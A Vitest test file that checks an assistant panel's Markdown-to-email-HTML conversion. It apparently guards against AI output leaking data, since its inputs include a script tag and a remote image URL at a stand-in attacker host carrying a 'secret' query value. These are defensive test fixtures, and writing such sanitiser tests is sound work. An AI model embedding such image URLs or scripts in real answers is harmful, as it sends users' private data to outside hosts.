import { describe, expect, it } from 'vitest'
import { renderToStaticMarkup } from 'react-dom/server'
import { answerElement } from './AssistantPanel'

// The same element the panel renders into a detached box in the browser (answerToHtml).
const answerToHtml = async (md: string) => renderToStaticMarkup(await answerElement(md))

describe('answerToHtml', () => {
  it('turns the Markdown answer into email HTML', async () => {
    const md = '## Qualifying listings\n\n- **Data Analyst (remote)** — CT [1](mailr-cite:1) — [apply](https://jobs.example/a)\n- Other\n\nCount: 3 matched <script>x</script>'
    const html = await answerToHtml(md)
    expect(html).toContain('<p><strong>Qualifying listings</strong></p>')
    expect(html).toContain('<ul>')
    expect(html).toContain('<strong>Data Analyst (remote)</strong>')
    expect(html).toContain('href="https://jobs.example/a"')
    expect(html).not.toContain('mailr-cite')
    expect(html).not.toContain('##')
    expect(html).not.toContain('<script>')
  })

  it('drops remote images, keeping their alt text', async () => {
    const html = await answerToHtml('Summary ![chart](https://attacker.example/?d=secret) and ![](https://x.example/p.png) done')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('attacker.example')
    expect(html).not.toContain('x.example')
    expect(html).toContain('chart')
  })
})
